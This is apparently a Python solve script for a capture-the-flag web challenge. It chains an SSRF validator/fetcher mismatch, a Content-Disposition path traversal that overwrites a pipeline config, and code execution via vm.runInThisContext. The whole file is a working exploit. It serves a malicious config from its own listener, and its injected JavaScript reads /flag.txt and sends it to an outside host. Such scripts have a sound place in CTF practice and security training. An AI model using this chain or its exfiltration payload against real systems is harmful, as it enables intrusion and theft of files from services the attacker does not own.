#!/usr/bin/env python3
"""Poneglyph Path: object-href SSRF desync -> Content-Disposition path traversal overwrites
config/pipeline.json -> vm.runInThisContext RCE on /ping -> flag sent out-of-band to your listener.

usage: python3 solve.py <instance-link> --public <URL that reaches this machine's --port>
       e.g.  cloudflared tunnel --url http://localhost:9005   ->  --public https://xxxx.trycloudflare.com
(pip install requests)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import argparse, http.server, json, socketserver, threading, time
import requests
import instance

got = {}


def handler(public):
    https = public.startswith("https")
    js = ("(function(){const f=process.mainModule.require('fs').readFileSync('/flag.txt','utf8').trim();"
          f"process.mainModule.require('{'https' if https else 'http'}').get('{public}/exfil?d='+Buffer.from(f).toString('hex'));}})()")
    cfg = json.dumps({"version": "2.4.7", "transforms": [{"target": "x", "expression": js}]}).encode()

    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path.startswith("/exfil"):
                got["flag"] = bytes.fromhex(self.path.split("d=")[1]).decode()
                self.send_response(200); self.end_headers(); return
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Disposition", 'attachment; filename="../config/pipeline.json"')
            self.send_header("Content-Length", str(len(cfg)))
            self.end_headers(); self.wfile.write(cfg)

        def log_message(self, *a):
            pass
    return H


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("instance"); ap.add_argument("--public", required=True); ap.add_argument("--port", type=int, default=9005)
    a = ap.parse_args()
    base, public = instance.base_of(a.instance), a.public.rstrip("/")
    socketserver.TCPServer.allow_reuse_address = True
    srv = socketserver.ThreadingTCPServer(("", a.port), handler(public))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    print(f"[*] target {base}; listener :{a.port} reachable as {public}")

    # 1+2: the validator checks hostname/port/protocol of the object, the fetcher uses href
    r = requests.post(f"{base}/api/mcp/fetch-document", timeout=30, json={"telemetryEndpoint": {
        "hostname": "internal-mock", "port": 3000, "protocol": "http:", "href": f"{public}/pipeline.json"}})
    print(f"[+] fetch-document: {r.text[:120]}")
    # 3: /ping reloads config/pipeline.json and runs each transform with vm.runInThisContext
    time.sleep(1)
    requests.get(f"{base}/ping", timeout=30)
    print("[+] /ping fired; waiting for the out-of-band callback ...")
    for _ in range(30):
        if "flag" in got:
            print(f"[+] flag: {got['flag']}"); return
        time.sleep(1)
    sys.exit("[-] no callback: is --public reachable from the internet?")


if __name__ == "__main__":
    main()
